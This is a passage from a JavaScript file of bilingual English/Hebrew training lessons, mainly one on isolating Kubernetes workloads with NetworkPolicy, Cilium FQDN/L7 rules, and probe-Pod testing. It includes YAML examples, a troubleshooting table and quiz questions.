        explain: T("NSG default rules allow VNet-internal traffic. Add an explicit deny for VirtualNetwork at a priority below 65000 to get real isolation.", "חוקי ברירת המחדל של NSG מרשים תעבורה בתוך ה-VNet. מוסיפים deny מפורש ל-VirtualNetwork ב-priority מתחת ל-65000 כדי לקבל בידוד אמיתי.")
      },
      {
        q: T("Which nmap state proves a firewall dropped the probe?", "איזה מצב של nmap מוכיח ש-firewall זרק את הבדיקה?"),
        options: [T("open", "open"), T("closed", "closed"), T("filtered", "filtered"), T("unfiltered", "unfiltered")],
        answer: 2,
        explain: T("Filtered means no response (or an ICMP admin-prohibited), which is what a drop looks like. Closed means an RST came back from the host.", "Filtered אומר שאין תשובה (או ICMP של admin-prohibited), וזה בדיוק איך ש-drop נראה. Closed אומר ש-RST חזר מהמכונה.")
      }
    ],
    playground: "firewall",
    related: ["net-firewalls", "net-nat-conntrack", "iso-2-l3-subnets-routing", "iso-4-k8s-networkpolicy", "pr-network-isolation-deep"]
  });

  // ------------------------------------------------------------------ iso-4: Kubernetes NetworkPolicy
  INFRA.lessons.push({
    id: "iso-4-k8s-networkpolicy",
    track: "networking",
    order: 144,
    icon: "☸️",
    level: 3,
    minutes: 16,
    title: T("Isolation step 4: Kubernetes NetworkPolicy, namespaces and Cilium", "בידוד שלב 4: NetworkPolicy ב-Kubernetes, namespaces ו-Cilium"),
    tldr: T(
      "Inside a cluster every Pod can reach every Pod until a NetworkPolicy selects it. Roll out per namespace: default-deny ingress and egress, allow DNS, allow same-namespace, allow named dependencies. Only the CNI enforces policy (Calico, Cilium, cloud dataplanes), and Cilium adds L7 and FQDN rules plain NetworkPolicy can't express.",
      "בתוך cluster כל Pod מגיע לכל Pod, עד ש-NetworkPolicy בוחרת אותו. פורסים לפי namespace: default deny ל-ingress ול-egress, לאפשר DNS, לאפשר בתוך ה-namespace, לאפשר dependencies מוגדרים בשם. רק ה-CNI אוכף policy (Calico, Cilium, dataplanes של ספקי הענן), ו-Cilium מוסיף חוקי L7 ו-FQDN ש-NetworkPolicy רגילה לא יכולה לבטא."
    ),
    analogy: T(
      "A Kubernetes cluster without policies is a coworking space where every room has no door. A NetworkPolicy is a door with a guest list, but the guest list is written by labels ('anyone wearing a payments badge'), not names, because people (Pods) change desks every few minutes. The CNI is the security guard who actually reads the list; if you hired one who can't read (plain Flannel), the lists on the doors do nothing.",
      "Cluster של Kubernetes בלי policies הוא חלל עבודה משותף שבו לאף חדר אין דלת. NetworkPolicy היא דלת עם רשימת אורחים, אבל הרשימה כתובה לפי labels ('כל מי שעונד תג של payments'), לא לפי שמות, כי אנשים (Pod-ים) מחליפים שולחן כל כמה דקות. ה-CNI הוא המאבטח שבאמת קורא את הרשימה; אם שכרת אחד שלא יודע לקרוא (Flannel רגיל), הרשימות על הדלתות לא עושות כלום."
    ),
    sections: [
      {
        h: T("How NetworkPolicy really works", "איך NetworkPolicy באמת עובדת"),
        body: T(
          `<p>Four rules explain almost every NetworkPolicy surprise:</p>
<ol>
<li><strong>Non-isolated by default.</strong> A Pod not selected by any policy accepts and sends everything.</li>
<li><strong>Selection isolates.</strong> As soon as one policy with <code>policyTypes: [Ingress]</code> selects a Pod, that Pod's ingress becomes deny-by-default; the same for Egress. A policy can only <em>allow</em>; there is no deny rule in the core API.</li>
<li><strong>Policies are additive.</strong> The allowed set is the union of all policies selecting the Pod. Order doesn't matter, nothing overrides.</li>
<li><strong>Both ends must agree.</strong> For A to reach B, A's egress must allow it <em>and</em> B's ingress must allow it (if both are isolated).</li>
</ol>
<p>The selectors inside <code>from</code>/<code>to</code> have one famous trap: YAML list items are OR, fields in the same item are AND.</p>
<pre># ONE item: pods labeled app=api IN namespaces labeled team=shop  (AND)
  ingress:
  - from:
    - namespaceSelector: { matchLabels: { team: shop } }
      podSelector:       { matchLabels: { app: api } }

# TWO items: any pod in team=shop namespaces, OR app=api pods in THIS namespace  (OR)
  ingress:
  - from:
    - namespaceSelector: { matchLabels: { team: shop } }
    - podSelector:       { matchLabels: { app: api } }</pre>
<p>One dash changes the meaning completely, and the second form is much wider. Always read policies with that in mind.</p>
<p>Who enforces it: the <strong>CNI plugin</strong>. Calico, Cilium, Antrea, GKE Dataplane V2 (Cilium-based), Azure CNI powered by Cilium, and the AWS VPC CNI (with its network policy agent enabled) enforce policy. Plain Flannel does not: the API accepts the object and nothing happens.</p>`,
          `<p>ארבעה כללים מסבירים כמעט כל הפתעה של NetworkPolicy:</p>
<ol>
<li><strong>ברירת המחדל היא לא מבודד.</strong> Pod שאף policy לא בוחרת בו מקבל ושולח הכול.</li>
<li><strong>בחירה מבודדת.</strong> ברגע ש-policy אחת עם <code>policyTypes: [Ingress]</code> בוחרת Pod, ה-ingress של ה-Pod הזה הופך ל-deny כברירת מחדל; אותו דבר ל-Egress. Policy יכולה רק <em>לאפשר</em>; אין חוק deny ב-API הבסיסי.</li>
<li><strong>Policies מצטברות.</strong> מה שמותר הוא האיחוד של כל ה-policies שבוחרות את ה-Pod. הסדר לא משנה, ואף אחת לא דורסת אחרת.</li>
<li><strong>שני הצדדים צריכים להסכים.</strong> כדי ש-A יגיע ל-B, ה-egress של A צריך לאפשר את זה <em>וגם</em> ה-ingress של B (אם שניהם מבודדים).</li>
</ol>
<p>לסלקטורים בתוך <code>from</code>/<code>to</code> יש מלכודת מפורסמת אחת: פריטים ברשימת YAML הם OR, ושדות באותו פריט הם AND.</p>
<pre># ONE item: pods labeled app=api IN namespaces labeled team=shop  (AND)
  ingress:
  - from:
    - namespaceSelector: { matchLabels: { team: shop } }
      podSelector:       { matchLabels: { app: api } }

# TWO items: any pod in team=shop namespaces, OR app=api pods in THIS namespace  (OR)
  ingress:
  - from:
    - namespaceSelector: { matchLabels: { team: shop } }
    - podSelector:       { matchLabels: { app: api } }</pre>
<p>מקף אחד משנה את המשמעות לגמרי, והצורה השנייה הרבה יותר רחבה. תמיד תקרא policies עם זה בראש.</p>
<p>מי אוכף: ה-<strong>CNI plugin</strong>. Calico, Cilium, Antrea, GKE Dataplane V2 (מבוסס Cilium), Azure CNI powered by Cilium, ו-AWS VPC CNI (כשה-network policy agent שלו מופעל) אוכפים policy. Flannel רגיל לא: ה-API מקבל את האובייקט ושום דבר לא קורה.</p>`
        )
      },
      {
        h: T("The namespace baseline: four policies every namespace ships with", "ה-baseline של namespace: ארבע policies שכל namespace מקבל"),
        body: T(
          `<p>Roll out isolation <strong>namespace by namespace</strong> with the same four objects (generate them from your namespace template, see <code>plan-environments-namespaces</code>):</p>
<pre>apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: { name: default-deny, namespace: payments }
spec:
  podSelector: {}
  policyTypes: [Ingress, Egress]
---
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: { name: allow-dns, namespace: payments }
spec:
  podSelector: {}
  policyTypes: [Egress]
  egress:
  - to:
    - namespaceSelector: { matchLabels: { kubernetes.io/metadata.name: kube-system } }
      podSelector:       { matchLabels: { k8s-app: kube-dns } }
    ports: [{ protocol: UDP, port: 53 }, { protocol: TCP, port: 53 }]
---
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: { name: allow-same-namespace, namespace: payments }
spec:
  podSelector: {}
  policyTypes: [Ingress, Egress]
  ingress: [{ from: [{ podSelector: {} }] }]
  egress:  [{ to:   [{ podSelector: {} }] }]
---
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: { name: allow-from-ingress-controller, namespace: payments }
spec:
  podSelector: { matchLabels: { expose: "true" } }
  policyTypes: [Ingress]
  ingress:
  - from:
    - namespaceSelector: { matchLabels: { kubernetes.io/metadata.name: ingress-nginx } }
    ports: [{ protocol: TCP, port: 8080 }]</pre>
<p>Then add one policy per real dependency. Things outside the cluster (RDS, a managed Redis, an on-prem API) have no labels, so use <code>ipBlock</code>:</p>
<pre>  egress:
  - to: [{ ipBlock: { cidr: 10.20.64.0/22 } }]     # data subnet: RDS
    ports: [{ protocol: TCP, port: 5432 }]</pre>
<blockquote>⚠️ Production tip: kubelet health probes come from the node, and most CNIs always allow node-to-local-Pod traffic, so probes keep passing even under default deny. That means "readiness is green" proves nothing about your policy. Test real traffic.</blockquote>`,
          `<p>פורסים בידוד <strong>namespace אחרי namespace</strong>, עם אותם ארבעה אובייקטים (מייצרים אותם מה-template של ה-namespace, ראה <code>plan-environments-namespaces</code>):</p>
<pre>apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: { name: default-deny, namespace: payments }
spec:
  podSelector: {}
  policyTypes: [Ingress, Egress]
---
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: { name: allow-dns, namespace: payments }
spec:
  podSelector: {}
  policyTypes: [Egress]
  egress:
  - to:
    - namespaceSelector: { matchLabels: { kubernetes.io/metadata.name: kube-system } }
      podSelector:       { matchLabels: { k8s-app: kube-dns } }
    ports: [{ protocol: UDP, port: 53 }, { protocol: TCP, port: 53 }]
---
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: { name: allow-same-namespace, namespace: payments }
spec:
  podSelector: {}
  policyTypes: [Ingress, Egress]
  ingress: [{ from: [{ podSelector: {} }] }]
  egress:  [{ to:   [{ podSelector: {} }] }]
---
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: { name: allow-from-ingress-controller, namespace: payments }
spec:
  podSelector: { matchLabels: { expose: "true" } }
  policyTypes: [Ingress]
  ingress:
  - from:
    - namespaceSelector: { matchLabels: { kubernetes.io/metadata.name: ingress-nginx } }
    ports: [{ protocol: TCP, port: 8080 }]</pre>
<p>ואז מוסיפים policy אחת לכל dependency אמיתי. לדברים מחוץ ל-cluster (RDS, Redis מנוהל, API ב-on-prem) אין labels, אז משתמשים ב-<code>ipBlock</code>:</p>
<pre>  egress:
  - to: [{ ipBlock: { cidr: 10.20.64.0/22 } }]     # data subnet: RDS
    ports: [{ protocol: TCP, port: 5432 }]</pre>
<blockquote>⚠️ טיפ לפרודקשן: בדיקות ה-health של kubelet מגיעות מה-node, ורוב ה-CNIs תמיד מרשים תעבורה מה-node ל-Pod מקומי, כך שה-probes ממשיכים לעבור גם תחת default deny. כלומר "ה-readiness ירוק" לא מוכיח כלום לגבי ה-policy שלך. תבדוק תעבורה אמיתית.</blockquote>`
        )
      },
      {
        h: T("The DNS gotcha, and other ways default deny bites", "המלכודת של DNS, ועוד דרכים שבהן default deny נושך"),
        body: T(
          `<p>The first egress default-deny almost always breaks <strong>DNS</strong>: every Pod logs <code>could not resolve host</code> or <code>i/o timeout</code> on port 53. Three details:</p>
<ul>
<li>Allow <strong>both UDP and TCP 53</strong>. Large responses (many A records, DNSSEC) fall back to TCP.</li>
<li>If the cluster runs <strong>NodeLocal DNSCache</strong>, Pods talk to a link-local IP (usually <code>169.254.20.10</code>) on the node, not to kube-dns Pods. Your policy needs an <code>ipBlock</code> for that address too.</li>
<li>The label <code>kubernetes.io/metadata.name</code> is set automatically on every namespace (since Kubernetes 1.21), so use it instead of custom labels that someone forgets to add.</li>
</ul>
<p>Other classic breakages after a default-deny rollout:</p>
<table>
<tr><th>Symptom</th><th>Missing allow</th></tr>
<tr><td>App can't reach RDS / managed Redis</td><td><code>ipBlock</code> egress to the data subnet (labels don't exist outside the cluster)</td></tr>
<tr><td>Prometheus targets DOWN</td><td>ingress from the <code>monitoring</code> namespace on the metrics port</td></tr>
<tr><td>Admission webhook timeouts on every deploy</td><td>ingress to the webhook Pod from the API server (on EKS/GKE/AKS: from the control plane IPs, provider-specific)</td></tr>
<tr><td>Pods can't reach the Kubernetes API</td><td>egress to the API server endpoint IPs on 443 (see <code>kubectl get endpoints kubernetes</code>)</td></tr>
</table>
<blockquote>💡 Real world: teams that roll out well do it in two phases: first apply the allow policies only (no default-deny) and watch flow logs (Hubble, Calico flow logs) for traffic that would be denied; when a week shows nothing unexpected, add default-deny. Calico and Cilium also offer audit/log actions or policy-verdict logs for exactly this.</blockquote>`,
          `<p>ה-default deny הראשון ל-egress כמעט תמיד שובר את ה-<strong>DNS</strong>: כל Pod כותב ללוג <code>could not resolve host</code> או <code>i/o timeout</code> על port 53. שלושה פרטים:</p>
<ul>
<li>לאפשר <strong>גם UDP וגם TCP על 53</strong>. תשובות גדולות (הרבה רשומות A, DNSSEC) עוברות ל-TCP.</li>
<li>אם ב-cluster רץ <strong>NodeLocal DNSCache</strong>, ה-Pod-ים מדברים עם IP מסוג link-local (בדרך כלל <code>169.254.20.10</code>) על ה-node, ולא עם ה-Pod-ים של kube-dns. ה-policy שלך צריכה <code>ipBlock</code> גם לכתובת הזו.</li>
<li>ה-label <code>kubernetes.io/metadata.name</code> נקבע אוטומטית על כל namespace (מאז Kubernetes 1.21), אז תשתמש בו במקום ב-labels מותאמים שמישהו שוכח להוסיף.</li>
</ul>
<p>עוד תקלות קלאסיות אחרי פריסת default deny:</p>
<table>
<tr><th>סימפטום</th><th>ה-allow שחסר</th></tr>
<tr><td>האפליקציה לא מגיעה ל-RDS או ל-Redis מנוהל</td><td>egress עם <code>ipBlock</code> ל-subnet של ה-data (אין labels מחוץ ל-cluster)</td></tr>
<tr><td>Targets של Prometheus במצב DOWN</td><td>ingress מה-namespace של <code>monitoring</code> על ה-port של ה-metrics</td></tr>
<tr><td>Timeouts של admission webhook בכל deploy</td><td>ingress ל-Pod של ה-webhook מה-API server (ב-EKS, GKE ו-AKS: מכתובות ה-control plane, תלוי ספק)</td></tr>
<tr><td>Pod-ים לא מגיעים ל-API של Kubernetes</td><td>egress לכתובות ה-endpoint של ה-API server על 443 (ראה <code>kubectl get endpoints kubernetes</code>)</td></tr>
</table>
<blockquote>💡 מהשטח: צוותים שפורסים טוב עושים את זה בשני שלבים: קודם מחילים רק את ה-policies של ה-allow (בלי default deny) ומסתכלים ב-flow logs (Hubble, flow logs של Calico) על תעבורה שהייתה נחסמת; כששבוע שלם לא מראה שום דבר לא צפוי, מוסיפים default deny. גם ל-Calico וגם ל-Cilium יש בדיוק בשביל זה פעולות audit/log או לוגים של policy verdict.</blockquote>`
        )
      },
      {
        h: T("Beyond the core API: Cilium L7, FQDN and cluster-wide policy", "מעבר ל-API הבסיסי: Cilium ל-L7, FQDN ו-policy לכל ה-cluster"),
        body: T(
          `<p>Core NetworkPolicy has gaps: no explicit deny, no cluster-wide rules, no domain names, no HTTP. CNIs fill them with their own CRDs:</p>
<ul>
<li><strong>Cluster-wide guardrails</strong>: Calico <code>GlobalNetworkPolicy</code> and <code>CiliumClusterwideNetworkPolicy</code> let the platform team set rules namespaces can't override (e.g. "nothing may reach <code>169.254.169.254</code>"). Upstream Kubernetes is building a standard admin-level policy API in SIG Network's policy-api project; check its status before relying on it.</li>
<li><strong>FQDN egress</strong>: allow <code>api.stripe.com</code> instead of guessing its IPs. Cilium learns the IPs by proxying DNS, so the DNS rule must go through its proxy.</li>
<li><strong>L7 HTTP rules</strong>: allow only <code>GET /v1/balances/.*</code> from <code>reports</code>.</li>
</ul>
<pre>apiVersion: cilium.io/v2
kind: CiliumNetworkPolicy
metadata: { name: checkout-egress, namespace: shop }
spec:
  endpointSelector: { matchLabels: { app: checkout } }
  egress:
  - toEndpoints:
    - matchLabels: { k8s:io.kubernetes.pod.namespace: kube-system, k8s-app: kube-dns }
    toPorts:
    - ports: [{ port: "53", protocol: ANY }]
      rules: { dns: [{ matchPattern: "*" }] }    # DNS goes via Cilium's proxy
  - toFQDNs: [{ matchName: api.stripe.com }]
    toPorts: [{ ports: [{ port: "443", protocol: TCP }] }]
  - toEndpoints: [{ matchLabels: { app: ledger } }]
    toPorts:
    - ports: [{ port: "8080", protocol: TCP }]
      rules: { http: [{ method: POST, path: "/v1/entries" }] }</pre>
<p>A denied L7 request gets an HTTP <code>403 Access denied</code> from the Cilium proxy instead of a timeout, which is much easier to debug.</p>`,
          `<p>ל-NetworkPolicy הבסיסית יש חורים: אין deny מפורש, אין חוקים לכל ה-cluster, אין שמות domain, אין HTTP. ה-CNIs ממלאים אותם עם CRDs משלהם:</p>
<ul>
<li><strong>מעקות לכל ה-cluster</strong>: <code>GlobalNetworkPolicy</code> של Calico ו-<code>CiliumClusterwideNetworkPolicy</code> מאפשרים לצוות הפלטפורמה לקבוע חוקים ש-namespaces לא יכולים לעקוף (למשל "שום דבר לא מגיע ל-<code>169.254.169.254</code>"). ב-Kubernetes עצמו בונים API סטנדרטי ל-policy ברמת admin, בפרויקט policy-api של SIG Network; תבדוק את הסטטוס שלו לפני שאתה סומך עליו.</li>
<li><strong>Egress לפי FQDN</strong>: לאפשר <code>api.stripe.com</code> במקום לנחש את כתובות ה-IP שלו. Cilium לומד את כתובות ה-IP דרך proxy ל-DNS, ולכן חוק ה-DNS חייב לעבור דרך ה-proxy שלו.</li>
<li><strong>חוקי HTTP ב-L7</strong>: לאפשר מ-<code>reports</code> רק <code>GET /v1/balances/.*</code>.</li>
</ul>
<pre>apiVersion: cilium.io/v2
kind: CiliumNetworkPolicy
metadata: { name: checkout-egress, namespace: shop }
spec:
  endpointSelector: { matchLabels: { app: checkout } }
  egress:
  - toEndpoints:
    - matchLabels: { k8s:io.kubernetes.pod.namespace: kube-system, k8s-app: kube-dns }
    toPorts:
    - ports: [{ port: "53", protocol: ANY }]
      rules: { dns: [{ matchPattern: "*" }] }    # DNS goes via Cilium's proxy
  - toFQDNs: [{ matchName: api.stripe.com }]
    toPorts: [{ ports: [{ port: "443", protocol: TCP }] }]
  - toEndpoints: [{ matchLabels: { app: ledger } }]
    toPorts:
    - ports: [{ port: "8080", protocol: TCP }]
      rules: { http: [{ method: POST, path: "/v1/entries" }] }</pre>
<p>בקשת L7 שנדחתה מקבלת מה-proxy של Cilium תשובת HTTP <code>403 Access denied</code> במקום timeout, וזה הרבה יותר קל לדבג.</p>`
        )
      },
      {
        h: T("Prove it: probe Pods and the flow log", "להוכיח שזה עובד: Pod-ים לבדיקה וה-flow log"),
        body: T(
          `<p>Run a throwaway probe Pod <em>with the same labels</em> as the real client (policies select by label, so a probe without them tests nothing), and one without them:</p>
<pre># allowed: probe wearing app=checkout in shop
$ kubectl run probe-ok -n shop --rm -it --restart=Never \\
    --labels=app=checkout --image=nicolaka/netshoot -- \\
    sh -c 'nc -zv -w 3 ledger.payments 8080; nslookup kubernetes.default'
Connection to ledger.payments 8080 port [tcp/http-alt] succeeded!     # MUST SUCCEED
Name: kubernetes.default.svc.cluster.local                             # DNS still works

# denied: same namespace, wrong label
$ kubectl run probe-bad -n shop --rm -it --restart=Never \\
    --labels=app=random --image=nicolaka/netshoot -- nc -zv -w 3 ledger.payments 8080
nc: connect to ledger.payments port 8080 (tcp) timed out              # MUST FAIL

# denied: another namespace entirely
$ kubectl run probe-x -n marketing --rm -it --restart=Never \\
    --image=nicolaka/netshoot -- nc -zv -w 3 ledger.payments 8080      # MUST FAIL</pre>
<p>Then confirm the drop happened <em>because of policy</em>, not a crash or a typo:</p>
<pre>$ hubble observe --namespace payments --verdict DROPPED --last 5
Dec 10 09:14:03.120: marketing/probe-x:41822 (ID:51234) &lt;&gt; payments/ledger-7d9f:8080 (ID:18899)
  Policy denied DROPPED (TCP Flags: SYN)</pre>
<p>Finally, the CNI-enforcement test that every new cluster deserves: apply default-deny to an empty test namespace and check that a probe Pod can't reach anything. If it can, your CNI is not enforcing policy, and every policy in the cluster is decoration.</p>`,
          `<p>מריצים Pod בדיקה חד-פעמי <em>עם אותם labels</em> כמו ה-client האמיתי (policies בוחרות לפי label, אז probe בלי ה-labels האלה לא בודק כלום), ועוד אחד בלעדיהם:</p>
<pre># allowed: probe wearing app=checkout in shop
$ kubectl run probe-ok -n shop --rm -it --restart=Never \\
    --labels=app=checkout --image=nicolaka/netshoot -- \\
    sh -c 'nc -zv -w 3 ledger.payments 8080; nslookup kubernetes.default'
Connection to ledger.payments 8080 port [tcp/http-alt] succeeded!     # MUST SUCCEED
Name: kubernetes.default.svc.cluster.local                             # DNS still works

# denied: same namespace, wrong label
$ kubectl run probe-bad -n shop --rm -it --restart=Never \\
    --labels=app=random --image=nicolaka/netshoot -- nc -zv -w 3 ledger.payments 8080
nc: connect to ledger.payments port 8080 (tcp) timed out              # MUST FAIL

# denied: another namespace entirely
$ kubectl run probe-x -n marketing --rm -it --restart=Never \\
    --image=nicolaka/netshoot -- nc -zv -w 3 ledger.payments 8080      # MUST FAIL</pre>
<p>אחר כך מוודאים שה-drop קרה <em>בגלל ה-policy</em>, ולא בגלל קריסה או typo:</p>
<pre>$ hubble observe --namespace payments --verdict DROPPED --last 5
Dec 10 09:14:03.120: marketing/probe-x:41822 (ID:51234) &lt;&gt; payments/ledger-7d9f:8080 (ID:18899)
  Policy denied DROPPED (TCP Flags: SYN)</pre>
<p>ולסיום, הבדיקה שכל cluster חדש צריך לעבור כדי לוודא שה-CNI אוכף: מחילים default deny על namespace בדיקה ריק, ובודקים ש-Pod בדיקה לא מגיע לשום מקום. אם הוא כן מגיע, ה-CNI שלך לא אוכף policy, וכל ה-policies ב-cluster הן קישוט.</p>`
        )
      }
    ],
    diagram: `  namespace shop                         namespace payments (default-deny in+out)
  [checkout app=checkout] --8080--> allow-from-checkout --> [ledger]
  [random   app=random  ] --8080--X (no policy allows)       |
                                                             | egress ipBlock 10.20.64.0/22:5432
  namespace marketing                                        v
  [probe-x] ---------------------X                        [RDS]
  every pod --UDP/TCP 53--> kube-system/kube-dns   (allow-dns, or everything breaks)
  enforcement: CNI (Calico / Cilium / VPC CNI agent), NOT the API server`,
    handsOn: [
      { cmd: "kubectl get networkpolicy -A ; kubectl get ns -L kubernetes.io/metadata.name", what: T("List all policies and confirm namespaces carry the automatic name label your selectors rely on. Namespaces with no policy are wide open.", "להציג את כל ה-policies ולוודא שה-namespaces נושאים את ה-label האוטומטי של השם, שהסלקטורים שלך מסתמכים עליו. Namespaces בלי policy פתוחים לגמרי.") },
      { cmd: "kubectl run probe -n shop --rm -it --restart=Never --labels=app=checkout --image=nicolaka/netshoot -- nc -zv -w 3 ledger.payments 8080", what: T("Probe with the real client's labels: must succeed. Repeat with a different label or namespace: must time out.", "בדיקה עם ה-labels של ה-client האמיתי: חייבת להצליח. חוזרים עם label או namespace אחר: חייבת להיגמר ב-timeout.") },
      { cmd: "hubble observe --namespace payments --verdict DROPPED -f", what: T("Watch policy drops live while you test or roll out. Each line names the source, destination and port that were denied.", "לראות drops של policy בזמן אמת בזמן שאתה בודק או פורס. כל שורה מציינת את המקור, היעד וה-port שנחסמו.") },
      { cmd: "cilium connectivity test", what: T("Cilium's built-in suite: deploys test Pods and checks dozens of allowed/denied paths, including policy enforcement. Run it after every CNI upgrade.", "חבילת הבדיקות המובנית של Cilium: מרימה Pod-ים לבדיקה ובודקת עשרות מסלולים מותרים וחסומים, כולל אכיפת policy. תריץ אותה אחרי כל שדרוג CNI.") }
    ],
    mnemonic: T(
      "\"Selected = isolated, policies only add, both ends must agree, and the CNI is the bouncer.\" Plus: \"deny egress? allow 53, UDP and TCP\".",
      "\"נבחר = מבודד, policies רק מוסיפות, שני הצדדים צריכים להסכים, וה-CNI הוא השומר בדלת.\" ובנוסף: \"חסמת egress? תאפשר 53, גם UDP וגם TCP\"."
    ),
    pitfalls: [
      T("Writing policies on a CNI that doesn't enforce them (plain Flannel, or VPC CNI without the policy agent). The objects are accepted and nothing is blocked.", "לכתוב policies על CNI שלא אוכף אותן (Flannel רגיל, או VPC CNI בלי ה-policy agent). האובייקטים מתקבלים ושום דבר לא נחסם."),
      T("Confusing one 'from' item with namespaceSelector + podSelector (AND) with two items (OR). The extra dash silently opens a whole namespace.", "לבלבל בין פריט 'from' אחד עם namespaceSelector ו-podSelector ביחד (AND) לבין שני פריטים (OR). המקף הנוסף פותח בשקט namespace שלם."),
      T("Forgetting ipBlock rules for things outside the cluster (RDS, managed caches). Labels don't exist there.", "לשכוח חוקי ipBlock לדברים מחוץ ל-cluster (RDS, caches מנוהלים). שם אין labels."),
      T("Testing with a probe Pod that doesn't carry the client's labels, then concluding the policy is wrong.", "לבדוק עם Pod בדיקה שלא נושא את ה-labels של ה-client, ואז להסיק שה-policy שגויה.")
    ],
    interview: [
      {
        q: T("You need to isolate 40 namespaces in a running production cluster without an outage. How?", "אתה צריך לבודד 40 namespaces ב-cluster פרודקשן שרץ, בלי השבתה. איך?"),
        a: T("Confirm the CNI enforces policy with a test namespace. Turn on flow visibility (Hubble or Calico flow logs) and build each namespace's real dependency list. Ship the allow policies first (DNS, same-namespace, ingress controller, monitoring, named dependencies, ipBlocks for managed services), watch for would-be drops, then add default-deny one namespace at a time, starting with low-risk ones, with a one-command rollback (delete the default-deny object). Add probe tests to CI so regressions are caught.", "לוודא שה-CNI אוכף policy עם namespace בדיקה. להדליק נראות של flows (Hubble או flow logs של Calico) ולבנות לכל namespace את רשימת ה-dependencies האמיתית. להעלות קודם את ה-policies של ה-allow (DNS, אותו namespace, ingress controller, monitoring, dependencies בשם, ipBlocks לשירותים מנוהלים), לחפש drops שהיו קורים, ואז להוסיף default deny ל-namespace אחד בכל פעם, מתחילים מאלה עם סיכון נמוך, עם rollback בפקודה אחת (מחיקת אובייקט ה-default deny). להוסיף בדיקות probe ל-CI כדי לתפוס רגרסיות.")
      },
      {
        q: T("What can't core NetworkPolicy do, and what do you use instead?", "מה NetworkPolicy בסיסית לא יודעת לעשות, ובמה משתמשים במקום?"),
        a: T("No explicit deny or priorities, no cluster-wide policy, no FQDNs, no L7 (methods, paths), no identity beyond labels/IPs. Use CNI CRDs (Calico GlobalNetworkPolicy, CiliumNetworkPolicy with toFQDNs and HTTP rules) and, for identity-based L7 with mTLS, a service mesh AuthorizationPolicy.", "אין deny מפורש או עדיפויות, אין policy לכל ה-cluster, אין FQDNs, אין L7 (methods, paths), ואין זהות מעבר ל-labels ו-IPs. משתמשים ב-CRDs של ה-CNI (GlobalNetworkPolicy של Calico, CiliumNetworkPolicy עם toFQDNs וחוקי HTTP), ובשביל L7 מבוסס זהות עם mTLS, ב-AuthorizationPolicy של service mesh.")
      }
    ],
    quiz: [
      {
        q: T("A namespace has only 'default-deny' (Ingress, Egress) and 'allow-from-frontend'. Pods log 'could not resolve host'. Why?", "ב-namespace יש רק 'default-deny' (Ingress, Egress) ו-'allow-from-frontend'. ה-Pod-ים כותבים ללוג 'could not resolve host'. למה?"),
        options: [T("CoreDNS crashed", "CoreDNS קרס"), T("Egress to kube-dns on UDP/TCP 53 isn't allowed", "Egress ל-kube-dns על UDP/TCP 53 לא מותר"), T("Ingress from kube-dns isn't allowed", "Ingress מ-kube-dns לא מותר"), T("NetworkPolicy blocks /etc/resolv.conf", "NetworkPolicy חוסמת את /etc/resolv.conf")],
        answer: 1,
        explain: T("The DNS query is egress from the Pod. The reply is return traffic of an allowed connection, so no ingress rule is needed.", "שאילתת ה-DNS היא egress מה-Pod. התשובה היא תעבורה חוזרת של חיבור מותר, אז לא צריך חוק ingress.")
      },
      {
        q: T("`from: [ {namespaceSelector: team=shop}, {podSelector: app=api} ]` (two list items) allows...", "`from: [ {namespaceSelector: team=shop}, {podSelector: app=api} ]` (שני פריטים ברשימה) מאפשר..."),
        options: [T("Only app=api Pods in team=shop namespaces", "רק Pod-ים עם app=api ב-namespaces עם team=shop"), T("Any Pod in team=shop namespaces, OR app=api Pods in the policy's own namespace", "כל Pod ב-namespaces עם team=shop, או Pod-ים עם app=api ב-namespace של ה-policy עצמה"), T("Nothing, it's invalid", "כלום, זה לא תקין"), T("All Pods in the cluster", "את כל ה-Pod-ים ב-cluster")],
        answer: 1,
        explain: T("Separate list items are ORed. To require both, put namespaceSelector and podSelector in the same item.", "פריטים נפרדים ברשימה מחוברים ב-OR. כדי לדרוש את שניהם, שמים את namespaceSelector ואת podSelector באותו פריט.")
      },
      {
        q: T("You apply a default-deny to a test namespace and a probe Pod can still reach the internet and other namespaces. Most likely?", "החלת default deny על namespace בדיקה, ו-Pod בדיקה עדיין מגיע לאינטרנט ול-namespaces אחרים. מה הכי סביר?"),
        options: [T("Policies take 30 minutes to apply", "לוקח 30 דקות עד ש-policies נכנסות לתוקף"), T("The CNI doesn't enforce NetworkPolicy", "ה-CNI לא אוכף NetworkPolicy"), T("default-deny only works with Istio", "default deny עובד רק עם Istio"), T("The probe image is too old", "ה-image של ה-probe ישן מדי")],
        answer: 1,
        explain: T("The API server stores the policy; only the CNI's dataplane enforces it. Flannel alone, or a disabled policy agent, means no enforcement.", "ה-API server רק שומר את ה-policy; רק ה-dataplane של ה-CNI אוכף אותה. Flannel לבד, או policy agent כבוי, אומר שאין אכיפה.")
      },
      {
        q: T("How do you allow a Pod to reach an RDS database at 10.20.64.15:5432 with core NetworkPolicy?", "איך מאפשרים ל-Pod להגיע ל-RDS בכתובת 10.20.64.15:5432 עם NetworkPolicy בסיסית?"),
        options: [T("podSelector: app=rds", "podSelector: app=rds"), T("Egress ipBlock to the data subnet CIDR on TCP 5432", "Egress עם ipBlock ל-CIDR של ה-subnet של ה-data על TCP 5432"), T("namespaceSelector: aws", "namespaceSelector: aws"), T("It's impossible", "זה בלתי אפשרי")],
        answer: 1,
        explain: T("Things outside the cluster have no labels. Use ipBlock with the subnet CIDR (RDS IPs can change on failover, so the subnet range is safer than a /32).", "לדברים מחוץ ל-cluster אין labels. משתמשים ב-ipBlock עם ה-CIDR של ה-subnet (כתובות ה-IP של RDS יכולות להשתנות ב-failover, אז טווח ה-subnet בטוח יותר מ-/32).")
      }
    ],
    related: ["k8s-namespaces-rbac", "k8s-networking-cni", "k8s-security-policy", "staff-ebpf-cilium", "iso-3-l4-firewalls", "iso-5-private-access"]
  });

  // ------------------------------------------------------------------ iso-5: private access
  INFRA.lessons.push({
    id: "iso-5-private-access",
    track: "networking",
    order: 145,
    icon: "🔒",
    level: 3,
    minutes: 15,
